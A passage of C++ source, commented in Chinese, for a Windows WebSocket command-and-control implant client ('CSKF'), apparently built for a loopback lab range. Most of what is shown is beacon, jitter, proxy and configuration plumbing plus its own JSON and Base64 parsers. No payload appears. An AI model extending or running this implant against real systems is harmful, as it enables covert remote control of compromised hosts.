        return TRUE;
    }
    return FALSE;
}

// ---------------------------------------------------------------------------
// 二、通用小工具：编码转换、时间、随机数、Base64、日志
// ---------------------------------------------------------------------------
std::string wide_to_utf8(const std::wstring& w) {
    if (w.empty()) return std::string();
    const int need = WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (need <= 0) return std::string();
    std::string s(static_cast<size_t>(need), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), &s[0], need, nullptr, nullptr);
    return s;
}

std::wstring utf8_to_wide(const std::string& s) {
    if (s.empty()) return std::wstring();
    const int need = MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (need <= 0) return std::wstring();
    std::wstring w(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.data(), static_cast<int>(s.size()), &w[0], need);
    return w;
}

std::string lower_ascii(std::string s) {
    for (char& c : s) {
        if (c >= 'A' && c <= 'Z') c = static_cast<char>(c - 'A' + 'a');
    }
    return s;
}

// 严格 UTF-8 校验：拒绝过长编码、代理项码点（U+D800–U+DFFF）与超过 U+10FFFF 的码点。
bool utf8_valid(const std::string& s) {
    const unsigned char* p = reinterpret_cast<const unsigned char*>(s.data());
    const size_t n = s.size();
    size_t i = 0;
    while (i < n) {
        const unsigned char c = p[i];
        if (c < 0x80) {
            ++i;
            continue;
        }
        int len = 0;
        unsigned int cp = 0;
        if ((c & 0xE0) == 0xC0) {
            len = 2;
            cp = c & 0x1F;
        } else if ((c & 0xF0) == 0xE0) {
            len = 3;
            cp = c & 0x0F;
        } else if ((c & 0xF8) == 0xF0) {
            len = 4;
            cp = c & 0x07;
        } else {
            return false;
        }
        if (i + static_cast<size_t>(len) > n) return false;
        for (int k = 1; k < len; ++k) {
            const unsigned char cc = p[i + static_cast<size_t>(k)];
            if ((cc & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (cc & 0x3F);
        }
        if (len == 2 && cp < 0x80) return false;
        if (len == 3 && cp < 0x800) return false;
        if (len == 3 && cp >= 0xD800 && cp <= 0xDFFF) return false;
        if (len == 4 && cp < 0x10000) return false;
        if (cp > 0x10FFFF) return false;
        i += static_cast<size_t>(len);
    }
    return true;
}

// 按 UTF-8 码点边界截断，避免把多字节字符切成非法序列（日志字段 msg 不超过 256 字符）。
std::string truncate_utf8(const std::string& s, size_t max_bytes) {
    if (s.size() <= max_bytes) return s;
    size_t n = max_bytes;
    while (n > 0 && (static_cast<unsigned char>(s[n]) & 0xC0) == 0x80) --n;
    return s.substr(0, n);
}

// 把服务端给出的原因字符串压成可打印 ASCII，防止不可见字符、非 UTF-8 字节进入日志。
std::string printable_ascii(const std::string& s, size_t max_chars) {
    std::string out;
    for (unsigned char c : s) {
        if (out.size() >= max_chars) break;
        out.push_back((c >= 0x20 && c < 0x7F) ? static_cast<char>(c) : '?');
    }
    return out;
}

std::string utc_now_iso() {
    SYSTEMTIME st;
    GetSystemTime(&st);
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ", st.wYear, st.wMonth, st.wDay, st.wHour,
                  st.wMinute, st.wSecond, st.wMilliseconds);
    return std::string(buf);
}

long long unix_now_ms() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER u;
    u.LowPart = ft.dwLowDateTime;
    u.HighPart = ft.dwHighDateTime;
    return static_cast<long long>((u.QuadPart - 116444736000000000ULL) / 10000ULL);
}

std::chrono::steady_clock::time_point now_steady() { return std::chrono::steady_clock::now(); }

long long ms_since(std::chrono::steady_clock::time_point t0) {
    return std::chrono::duration_cast<std::chrono::milliseconds>(now_steady() - t0).count();
}

// 非密码学随机数（xorshift64*）：只用于 beacon 抖动与退避抖动；WebSocket 掩码键与
// Sec-WebSocket-Key 随机数由 WinHTTP 栈用系统 CSPRNG 生成，本程序不自行生成握手随机数。
std::atomic<unsigned long long> g_rng_state(0);

unsigned long long random_u64() {
    unsigned long long s = g_rng_state.load(std::memory_order_relaxed);
    if (s == 0) {
        LARGE_INTEGER q;
        QueryPerformanceCounter(&q);
        s = static_cast<unsigned long long>(q.QuadPart) ^ (static_cast<unsigned long long>(GetTickCount64()) << 21) ^
            (static_cast<unsigned long long>(GetCurrentProcessId()) << 7) ^ static_cast<unsigned long long>(GetCurrentThreadId()) ^
            0x9E3779B97F4A7C15ULL;
        if (s == 0) s = 0x9E3779B97F4A7C15ULL;
    }
    s ^= s >> 12;
    s ^= s << 25;
    s ^= s >> 27;
    g_rng_state.store(s, std::memory_order_relaxed);
    return s * 2685821657736338717ULL;
}

unsigned int random_u32() { return static_cast<unsigned int>(random_u64() >> 32); }

bool parse_u32(const std::string& s, unsigned int& out) {
    if (s.empty() || s.size() > 10) return false;
    unsigned long long v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + static_cast<unsigned long long>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<unsigned int>(v);
    return true;
}

bool parse_i32(const std::string& s, int& out) {
    if (s.empty() || s.size() > 11) return false;
    bool neg = false;
    size_t i = 0;
    if (s[0] == '-') {
        neg = true;
        i = 1;
        if (s.size() == 1) return false;
    }
    long long v = 0;
    for (; i < s.size(); ++i) {
        const char c = s[i];
        if (c < '0' || c > '9') return false;
        v = v * 10 + (c - '0');
        if (v > 2147483648LL) return false;
    }
    if (neg) {
        if (v > 2147483648LL) return false;
        out = (v == 2147483648LL) ? (-2147483647 - 1) : -static_cast<int>(v);
    } else {
        if (v > 2147483647LL) return false;
        out = static_cast<int>(v);
    }
    return true;
}

bool is_hex16(const std::string& s) {
    if (s.size() != 16) return false;
    for (char c : s) {
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
    }
    return true;
}

int b64_val(unsigned char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}

// 标准 Base64 严格解码（RFC 4648 §4 字母表、必须有填充、拒绝空白换行与非规范填充位）。
bool b64_decode_strict(const std::string& in, std::string& out) {
    out.clear();
    if (in.size() % 4 != 0) return false;
    if (in.empty()) return true;
    for (size_t i = 0; i < in.size(); i += 4) {
        const unsigned char c0 = static_cast<unsigned char>(in[i]);
        const unsigned char c1 = static_cast<unsigned char>(in[i + 1]);
        const unsigned char c2 = static_cast<unsigned char>(in[i + 2]);
        const unsigned char c3 = static_cast<unsigned char>(in[i + 3]);
        const bool p2 = (c2 == '=');
        const bool p3 = (c3 == '=');
        if (p2 && !p3) return false;              // 填充只能从第三或第四个字符开始，且 '=' 只出现在末尾
        if (p2 && i + 4 != in.size()) return false;
        const int v0 = b64_val(c0);
        const int v1 = b64_val(c1);
        if (v0 < 0 || v1 < 0) return false;
        const int v2 = p2 ? 0 : b64_val(c2);
        const int v3 = p3 ? 0 : b64_val(c3);
        if (v2 < 0 || v3 < 0) return false;
        if (p2 && (v1 & 0x0F) != 0) return false;  // 2 个 '=' 时第 2 个字符低 4 位必须为 0
        if (!p2 && p3 && (v2 & 0x03) != 0) return false;  // 1 个 '=' 时第 3 个字符低 2 位必须为 0
        out.push_back(static_cast<char>((v0 << 2) | (v1 >> 4)));
        if (!p2) out.push_back(static_cast<char>(((v1 & 0x0F) << 4) | (v2 >> 2)));
        if (!p3) out.push_back(static_cast<char>(((v2 & 0x03) << 6) | v3));
    }
    return true;
}

// JSON 字符串转义：控制字符 < 0x20 用 \u00XX，其余非 ASCII 字节原样输出（输入已保证是合法 UTF-8）。
void append_json_escaped(std::string& out, const std::string& s) {
    out.push_back('"');
    for (unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", static_cast<unsigned int>(c));
                    out += buf;
                } else {
                    out.push_back(static_cast<char>(c));
                }
        }
    }
    out.push_back('"');
}

// ---------------------------------------------------------------------------
// 三、最小 JSON 实现（构建信封、配置文件与接收解析共用；不依赖卡外头文件）
// ---------------------------------------------------------------------------
struct Json {
    enum Type { NUL, BOOL, NUM, STR, ARR, OBJ };
    Type type = NUL;
    bool b = false;
    bool is_int = false;       // NUM 且没有小数/指数部分，值存入 i
    long long i = 0;
    double d = 0.0;
    std::string s;
    std::vector<Json> arr;
    std::vector<std::pair<std::string, Json>> obj;

    static Json make_null() { return Json(); }
    static Json make_bool(bool v) {
        Json j;
        j.type = BOOL;
        j.b = v;
        return j;
    }
    static Json make_int(long long v) {
        Json j;
        j.type = NUM;
        j.is_int = true;
        j.i = v;
        j.d = static_cast<double>(v);
        return j;
    }
    static Json make_num(double v) {
        Json j;
        j.type = NUM;
        j.is_int = false;
        j.d = v;
        return j;
    }
    static Json make_str(const std::string& v) {
        Json j;
        j.type = STR;
        j.s = v;
        return j;
    }
    static Json make_arr() {
        Json j;
        j.type = ARR;
        return j;
    }
    static Json make_obj() {
        Json j;
        j.type = OBJ;
        return j;
    }
    const Json* find(const char* k) const {
        if (type != OBJ) return nullptr;
        for (const auto& kv : obj) {
            if (kv.first == k) return &kv.second;
        }
        return nullptr;
    }
    void set(const char* k, Json v) {
        for (auto& kv : obj) {
            if (kv.first == k) {
                kv.second = std::move(v);
                return;
            }
        }
        obj.emplace_back(k, std::move(v));
    }
};

void dump_json(const Json& j, std::string& out) {
    switch (j.type) {
        case Json::NUL: out += "null"; break;
        case Json::BOOL: out += (j.b ? "true" : "false"); break;
        case Json::NUM:
            if (j.is_int) {
                out += std::to_string(j.i);
            } else {
                char buf[40];
                std::snprintf(buf, sizeof(buf), "%.17g", j.d);
                out += buf;
            }
            break;
        case Json::STR: append_json_escaped(out, j.s); break;
        case Json::ARR:
            out.push_back('[');
            for (size_t k = 0; k < j.arr.size(); ++k) {
                if (k) out.push_back(',');
                dump_json(j.arr[k], out);
            }
            out.push_back(']');
            break;
        case Json::OBJ:
            out.push_back('{');
            for (size_t k = 0; k < j.obj.size(); ++k) {
                if (k) out.push_back(',');
                append_json_escaped(out, j.obj[k].first);
                out.push_back(':');
                dump_json(j.obj[k].second, out);
            }
            out.push_back('}');
            break;
    }
}

std::string dump_json_str(const Json& j) {
    std::string out;
    dump_json(j, out);
    return out;
}

// 递归下降解析器：拒绝 BOM、非法 UTF-8、重复键、NaN/Infinity、前导零、尾随数据与非对象顶层。
class JsonParser {
public:
    explicit JsonParser(const std::string& t) : t_(t) {}

    bool parse_object(Json& out, std::string& err) {
        skip_ws();
        if (!parse_value(out, 0, err)) return false;
        skip_ws();
        if (p_ != t_.size()) {
            err = "trailing data after JSON value";
            return false;
        }
        if (out.type != Json::OBJ) {
            err = "top-level JSON value is not an object";
            return false;
        }
        return true;
    }

private:
    const std::string& t_;
    size_t p_ = 0;

    void skip_ws() {
        while (p_ < t_.size()) {
            const char c = t_[p_];
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') {
                ++p_;
            } else {
                break;
            }
        }
    }

    bool parse_value(Json& out, int depth, std::string& err) {
        if (depth > 32) {
            err = "JSON nesting too deep";
            return false;
        }
        if (p_ >= t_.size()) {
            err = "unexpected end of JSON";
            return false;
        }
        const char c = t_[p_];
        if (c == '{') return parse_obj(out, depth, err);
        if (c == '[') return parse_arr(out, depth, err);
        if (c == '"') {
            out = Json();
            out.type = Json::STR;
            return parse_string(out.s, err);
        }
        if (c == 't') return parse_literal("true", Json::make_bool(true), out, err);
        if (c == 'f') return parse_literal("false", Json::make_bool(false), out, err);
        if (c == 'n') return parse_literal("null", Json::make_null(), out, err);
        if (c == '-' || (c >= '0' && c <= '9')) return parse_number(out, err);
        err = "unexpected character in JSON value";
        return false;
    }

    bool parse_literal(const char* lit, const Json& val, Json& out, std::string& err) {
        const size_t n = std::strlen(lit);
        if (t_.compare(p_, n, lit) != 0) {
            err = "invalid JSON literal";
            return false;
        }
        p_ += n;
        out = val;
        return true;
    }

    static void append_utf8(std::string& out, unsigned int cp) {
        if (cp < 0x80) {
            out.push_back(static_cast<char>(cp));
        } else if (cp < 0x800) {
            out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else if (cp < 0x10000) {
            out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else {
            out.push_back(static_cast<char>(0xF0 | (cp >> 18)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 12) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        }
    }

    bool parse_hex4(unsigned int& v) {
        if (p_ + 4 > t_.size()) return false;
        v = 0;
        for (int k = 0; k < 4; ++k) {
            const char c = t_[p_++];
            v <<= 4;
            if (c >= '0' && c <= '9') v |= static_cast<unsigned int>(c - '0');
            else if (c >= 'a' && c <= 'f') v |= static_cast<unsigned int>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= static_cast<unsigned int>(c - 'A' + 10);
            else return false;
        }
        return true;
    }

    bool parse_string(std::string& out, std::string& err) {
        out.clear();
        if (p_ >= t_.size() || t_[p_] != '"') {
            err = "expected string";
            return false;
        }
        ++p_;
        while (p_ < t_.size()) {
            const unsigned char c = static_cast<unsigned char>(t_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) {
                err = "unescaped control character in string";
                return false;
            }
            if (c != '\\') {
                out.push_back(static_cast<char>(c));
                continue;
            }
            if (p_ >= t_.size()) {
                err = "unterminated escape sequence";
                return false;
            }
            const char e = t_[p_++];
            switch (e) {
                case '"': out.push_back('"'); break;
                case '\\': out.push_back('\\'); break;
                case '/': out.push_back('/'); break;
                case 'b': out.push_back('\b'); break;
                case 'f': out.push_back('\f'); break;
                case 'n': out.push_back('\n'); break;
                case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!parse_hex4(cp)) {
                        err = "invalid \\u escape";
                        return false;
                    }
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        // 高位代理项必须紧跟 \uDC00–\uDFFF 低位代理项，否则按孤立代理项拒绝（D03 第 3.1 节）
                        if (p_ + 2 > t_.size() || t_[p_] != '\\' || t_[p_ + 1] != 'u') {
                            err = "lone high surrogate in string";
                            return false;
                        }
                        p_ += 2;
                        unsigned int lo = 0;
                        if (!parse_hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) {
                            err = "invalid low surrogate in string";
                            return false;
                        }
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                        err = "lone low surrogate in string";
                        return false;
                    }
                    append_utf8(out, cp);
                    break;
                }
                default:
                    err = "invalid escape character";
                    return false;
            }
        }
        err = "unterminated string";
        return false;
    }

    bool parse_number(Json& out, std::string& err) {
        const size_t start = p_;
        if (t_[p_] == '-') ++p_;
        if (p_ >= t_.size()) {
            err = "invalid number";
            return false;
        }
        if (t_[p_] == '0') {
            ++p_;
        } else if (t_[p_] >= '1' && t_[p_] <= '9') {
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        } else {
            err = "invalid number";
            return false;
        }
        bool is_float = false;
        if (p_ < t_.size() && t_[p_] == '.') {
            is_float = true;
            ++p_;
            if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') {
                err = "invalid number fraction";
                return false;
            }
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        }
        if (p_ < t_.size() && (t_[p_] == 'e' || t_[p_] == 'E')) {
            is_float = true;
            ++p_;
            if (p_ < t_.size() && (t_[p_] == '+' || t_[p_] == '-')) ++p_;
            if (p_ >= t_.size() || t_[p_] < '0' || t_[p_] > '9') {
                err = "invalid number exponent";
                return false;
            }
            while (p_ < t_.size() && t_[p_] >= '0' && t_[p_] <= '9') ++p_;
        }
        const std::string num = t_.substr(start, p_ - start);
        if (!is_float) {
            errno = 0;
            char* endp = nullptr;
            const long long v = std::strtoll(num.c_str(), &endp, 10);
            if (errno == ERANGE || endp == nullptr || *endp != '\0') {
                err = "integer out of range";
                return false;
            }
            out = Json::make_int(v);
        } else {
            errno = 0;
            char* endp = nullptr;
            const double v = std::strtod(num.c_str(), &endp);
            if (endp == nullptr || *endp != '\0' || !(v == v) || v > 1.7976931348623157e308 || v < -1.7976931348623157e308) {
                err = "invalid floating point number";
                return false;
            }
            out = Json::make_num(v);
        }
        return true;
    }

    bool parse_arr(Json& out, int depth, std::string& err) {
        ++p_;  // '['
        out = Json::make_arr();
        skip_ws();
        if (p_ < t_.size() && t_[p_] == ']') {
            ++p_;
            return true;
        }
        for (;;) {
            skip_ws();
            Json v;
            if (!parse_value(v, depth + 1, err)) return false;
            out.arr.push_back(std::move(v));
            skip_ws();
            if (p_ >= t_.size()) {
                err = "unterminated array";
                return false;
            }
            if (t_[p_] == ',') {
                ++p_;
                continue;
            }
            if (t_[p_] == ']') {
                ++p_;
                return true;
            }
            err = "expected ',' or ']' in array";
            return false;
        }
    }

    bool parse_obj(Json& out, int depth, std::string& err) {
        ++p_;  // '{'
        out = Json::make_obj();
        skip_ws();
        if (p_ < t_.size() && t_[p_] == '}') {
            ++p_;
            return true;
        }
        for (;;) {
            skip_ws();
            std::string key;
            if (!parse_string(key, err)) return false;
            for (const auto& kv : out.obj) {
                if (kv.first == key) {
                    err = "duplicate object key";
                    return false;
                }
            }
            skip_ws();
            if (p_ >= t_.size() || t_[p_] != ':') {
                err = "expected ':' after object key";
                return false;
            }
            ++p_;
            skip_ws();
            Json v;
            if (!parse_value(v, depth + 1, err)) return false;
            out.obj.emplace_back(std::move(key), std::move(v));
            skip_ws();
            if (p_ >= t_.size()) {
                err = "unterminated object";
                return false;
            }
            if (t_[p_] == ',') {
                ++p_;
                continue;
            }
            if (t_[p_] == '}') {
                ++p_;
                return true;
            }
            err = "expected ',' or '}' in object";
            return false;
        }
    }
};

// 严格解析一个 JSON 文本为顶层对象：先拒绝 UTF-8 BOM 与非法 UTF-8（D03 第 3.1 节）。
bool parse_json_object_strict(const std::string& text, Json& out, std::string& err) {
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF) {
        err = "UTF-8 BOM is not allowed";
        return false;
    }
    if (!utf8_valid(text)) {
        err = "invalid UTF-8 sequence";
        return false;
    }
    JsonParser parser(text);
    return parser.parse_object(out, err);
}

// ---------------------------------------------------------------------------
// 四、日志（JSON Lines 到 stderr，字段按 D02 第 4 节）与致命错误
// ---------------------------------------------------------------------------
struct Fatal {
    int exit_code;
    std::string code;
    std::string msg;
};

[[noreturn]] void fatal(int rc, std::string code, std::string msg) { throw Fatal{rc, std::move(code), std::move(msg)}; }

void log_event(const char* level, const std::string& event, int rc, const std::string& msg, const std::string& err = "",
               const std::string& sid = "", const std::string& tid = "", long long bytes = -1,
               long long duration_ms = -1) {
    Json o = Json::make_obj();
    o.set("ts", Json::make_str(utc_now_iso()));
    o.set("level", Json::make_str(level));
    o.set("component", Json::make_str("implant"));
    o.set("event", Json::make_str(event));
    o.set("session_id", Json::make_str(sid));
    o.set("task_id", Json::make_str(tid));
    o.set("rc", Json::make_int(rc));
    o.set("msg", Json::make_str(truncate_utf8(utf8_valid(msg) ? msg : printable_ascii(msg, 256), 256)));
    if (!err.empty()) o.set("err", Json::make_str(truncate_utf8(utf8_valid(err) ? err : printable_ascii(err, 256), 256)));
    if (!g_remote.empty()) o.set("remote_addr", Json::make_str(g_remote));
    if (bytes >= 0) o.set("bytes", Json::make_int(bytes));
    if (duration_ms >= 0) o.set("duration_ms", Json::make_int(duration_ms));
    std::string line;
    dump_json(o, line);
    line.push_back('\n');
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}

// WinHTTP 错误码文字化：数值与符号名一起写入日志，便于对照官方文档排查。
std::string winhttp_err(DWORD e) {
    switch (e) {
        case ERROR_WINHTTP_TIMEOUT: return "12002 ERROR_WINHTTP_TIMEOUT";
        case ERROR_WINHTTP_NAME_NOT_RESOLVED: return "12007 ERROR_WINHTTP_NAME_NOT_RESOLVED";
        case ERROR_WINHTTP_INVALID_OPTION: return "12009 ERROR_WINHTTP_INVALID_OPTION";
        case ERROR_WINHTTP_LOGIN_FAILURE: return "12015 ERROR_WINHTTP_LOGIN_FAILURE";
        case ERROR_WINHTTP_OPERATION_CANCELLED: return "12017 ERROR_WINHTTP_OPERATION_CANCELLED";
        case ERROR_WINHTTP_CANNOT_CONNECT: return "12029 ERROR_WINHTTP_CANNOT_CONNECT";
        case ERROR_WINHTTP_CONNECTION_ERROR: return "12030 ERROR_WINHTTP_CONNECTION_ERROR";
        case ERROR_WINHTTP_INVALID_SERVER_RESPONSE: return "12152 ERROR_WINHTTP_INVALID_SERVER_RESPONSE";
        case ERROR_WINHTTP_SECURE_FAILURE: return "12175 ERROR_WINHTTP_SECURE_FAILURE";
        case ERROR_INVALID_OPERATION: return "4317 ERROR_INVALID_OPERATION";
        default: return "winhttp/win32 error " + std::to_string(e);
    }
}

// ---------------------------------------------------------------------------
// 五、配置：占位符四层合并（命令行 > 环境变量 > JSON > 编译宏）与校验
// ---------------------------------------------------------------------------
struct Config {
    std::string c2_host;
    unsigned int c2_port = 8443;
    std::string uri;
    std::string ws_path;          // <URI> 去掉末尾 "/" 后拼接 "/ws"（D04 §10.2）
    std::string auth_token;
    std::string session_id;
    unsigned int beacon_interval = 60;
    int jitter = 20;
    unsigned int max_frame = 1048576;
    std::string frame_encoding;   // "json"=文本帧（发送侧）| "length-prefix"=二进制帧
    std::string proxy_url;        // 空串=系统代理；否则显式 HTTP 代理
    bool no_proxy = false;        // --no-proxy：直连，忽略系统代理与 proxy_url（自检用）
    bool explicit_proxy = false;
    std::wstring proxy_w;         // WinHTTP 代理串 host:port
    std::string proxy_display;    // 日志用 host:port（不含任何凭据）
    std::string auth_mode = "header";  // header | first-frame（D04 §10.2 的两种鉴权方式）
    int max_beacons = 0;          // 0=持续运行；N>0=完成 N 轮 beacon 后退出 0（自检参数）
    int recv_wait_ms = 2000;      // 每轮 beacon 后等待 task/ack/error 的本地窗口（自检参数）
};

struct RawVal {
    std::string v;
    std::string src;  // macro | json | env | cli
};

bool read_file_bytes(const std::wstring& path, std::string& out, size_t max_bytes, bool& too_large) {
    too_large = false;
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz)) {
        CloseHandle(h);
        return false;
    }
    if (sz.QuadPart < 0 || static_cast<unsigned long long>(sz.QuadPart) > static_cast<unsigned long long>(max_bytes)) {
        too_large = true;
        CloseHandle(h);
        return true;
    }
    out.resize(static_cast<size_t>(sz.QuadPart));
    size_t got = 0;
    while (got < out.size()) {
        DWORD n = 0;
        const DWORD want = static_cast<DWORD>(std::min<size_t>(out.size() - got, 1u << 20));
        if (!ReadFile(h, &out[got], want, &n, nullptr) || n == 0) break;
        got += n;
    }
    out.resize(got);
    CloseHandle(h);
    return true;
}

void print_usage() {
    std::fputs(
        "CSKF WebSocket C2 客户端（R-C2X-08）\n"
        "用法: WebSocketC2.exe [选项]\n"
        "  --config <path>           JSON 配置文件，默认 ./cskf.json\n"
        "  --c2-host <host>          目标主机（占位符 <C2_HOST>）\n"
        "  --c2-port <port>          目标端口（<C2_PORT>）\n"
        "  --uri <path>              基础路径（<URI>），WebSocket 端点为 <URI>/ws\n"
        "  --session-id <hex16>      会话 ID（<SESSION_ID>），注册后以服务端返回为准\n"
        "  --beacon-interval <sec>   beacon 间隔秒（<BEACON_INTERVAL>）\n"
        "  --jitter <pct>            抖动百分比（<JITTER>）\n"
        "  --max-frame <bytes>       单帧上限（<MAX_FRAME>）\n"
        "  --frame-encoding <enc>    json（文本帧）| length-prefix（二进制长度前缀帧）（<FRAME_ENCODING>）\n"
        "  --proxy-url <url>         HTTP 代理 http://host:port（<PROXY_URL>）\n"
        "  --no-proxy                直连，不用系统代理与 proxy_url（自检用）\n"
        "  --auth-mode <mode>        header（握手带 Authorization）| first-frame（首帧 register 带 token）\n"
        "  --max-beacons <n>         完成 n 轮 beacon 后退出 0，0 表示持续运行\n"
        "  --recv-wait-ms <ms>       每轮 beacon 后等待 task/ack 的窗口毫秒（100–60000）\n"
        "  --help                    显示本帮助\n"
        "令牌只从 CSKF_AUTH_TOKEN 环境变量或未入库配置文件的 auth_token 字段读取，不接受命令行参数。\n",
        stdout);
}

Config load_config(bool& help) {
    help = false;
    int argc = 0;
    LPWSTR* wargv = CommandLineToArgvW(GetCommandLineW(), &argc);
    if (!wargv) fatal(1, "E_ARG", "CommandLineToArgvW failed");
    std::vector<std::string> args;
    for (int i = 1; i < argc; ++i) args.push_back(wide_to_utf8(wargv[i]));
    LocalFree(wargv);

    std::map<std::string, RawVal> raw;
    auto set_raw = [&](const std::string& k, const std::string& v, const std::string& src) {
        RawVal r;
        r.v = v;
        r.src = src;
        raw[k] = r;
    };
    // 1) 编译期默认宏（只指向回环靶场）
    set_raw("c2_host", CSKF_C2_HOST_DEFAULT, "macro");
    set_raw("c2_port", std::to_string(CSKF_C2_PORT_DEFAULT), "macro");
    set_raw("uri", CSKF_URI_DEFAULT, "macro");
    set_raw("session_id", CSKF_SESSION_ID_DEFAULT, "macro");
    set_raw("beacon_interval", std::to_string(CSKF_BEACON_INTERVAL_DEFAULT), "macro");
    set_raw("jitter", std::to_string(CSKF_JITTER_DEFAULT), "macro");
    set_raw("max_frame", std::to_string(CSKF_MAX_FRAME_DEFAULT), "macro");
    set_raw("frame_encoding", CSKF_FRAME_ENCODING_DEFAULT, "macro");
    set_raw("proxy_url", CSKF_PROXY_URL_DEFAULT, "macro");
    raw["auth_token"] = RawVal{"", "none"};  // 无默认值、无宏，必须运行时注入

    // 2) 命令行选项解析
    std::string cli_config;
    bool has_cli_config = false;
    std::map<std::string, std::string> extra;
    extra["auth_mode"] = "header";
    extra["max_beacons"] = "0";
    extra["recv_wait_ms"] = "2000";
    for (size_t i = 0; i < args.size(); ++i) {
        const std::string& a = args[i];
        auto need = [&](const char* opt) -> std::string {
            if (i + 1 >= args.size()) fatal(1, "E_ARG", std::string("option ") + opt + " requires a value");
            return args[++i];
        };
        if (a == "--help" || a == "-h") {
            help = true;
            return Config();
        } else if (a == "--config") {
            cli_config = need("--config");
            has_cli_config = true;
        } else if (a == "--c2-host") {
            set_raw("c2_host", need("--c2-host"), "cli");
        } else if (a == "--c2-port") {
            set_raw("c2_port", need("--c2-port"), "cli");
        } else if (a == "--uri") {
            set_raw("uri", need("--uri"), "cli");
        } else if (a == "--session-id") {
            set_raw("session_id", need("--session-id"), "cli");
        } else if (a == "--beacon-interval") {
            set_raw("beacon_interval", need("--beacon-interval"), "cli");
        } else if (a == "--jitter") {
            set_raw("jitter", need("--jitter"), "cli");
        } else if (a == "--max-frame") {
            set_raw("max_frame", need("--max-frame"), "cli");
        } else if (a == "--frame-encoding") {
            set_raw("frame_encoding", need("--frame-encoding"), "cli");
        } else if (a == "--proxy-url") {
            set_raw("proxy_url", need("--proxy-url"), "cli");
        } else if (a == "--auth-mode") {
            extra["auth_mode"] = need("--auth-mode");
        } else if (a == "--max-beacons") {
            extra["max_beacons"] = need("--max-beacons");
        } else if (a == "--recv-wait-ms") {
            extra["recv_wait_ms"] = need("--recv-wait-ms");
        } else if (a == "--no-proxy") {
            extra["no_proxy"] = "1";
        } else {
            fatal(1, "E_ARG", "unknown option: " + a);
        }
    }

    // 3) 配置文件路径：--config > CSKF_CONFIG > 宏默认 ./cskf.json
    std::string cfg_path;
    bool explicit_cfg = false;
    if (has_cli_config) {
        cfg_path = cli_config;
        explicit_cfg = true;
    } else {
        const char* ec = std::getenv("CSKF_CONFIG");
        if (ec && *ec) {
            cfg_path = ec;
            explicit_cfg = true;
        } else {
            cfg_path = CSKF_CONFIG_DEFAULT;
        }
    }
    std::string cfg_text;
    bool too_large = false;
    if (!read_file_bytes(utf8_to_wide(cfg_path), cfg_text, kMaxConfigBytes, too_large)) {
        if (explicit_cfg) fatal(1, "E_ARG", "config file cannot be read: " + cfg_path);
        // 默认路径不存在：跳过文件层，只合并环境变量与默认值（D02 第 3.2 节）
    } else {
        if (too_large) fatal(3, "E_JSON", "config file exceeds 1 MiB");
        Json root;
        std::string jerr;
        if (!parse_json_object_strict(cfg_text, root, jerr)) fatal(3, "E_JSON", "config JSON invalid: " + jerr);
        const std::set<std::string> known_str = {"c2_host", "uri", "auth_token", "session_id", "frame_encoding", "proxy_url"};
        const std::set<std::string> known_num = {"c2_port", "beacon_interval", "jitter", "max_frame"};
        size_t ignored = 0;
        for (const auto& kv : root.obj) {
            const std::string& k = kv.first;
            const Json& v = kv.second;
            if (known_str.count(k)) {
                if (v.type != Json::STR) fatal(3, "E_VERIFY", "config field '" + k + "' must be a string");
                set_raw(k, v.s, "json");
            } else if (known_num.count(k)) {
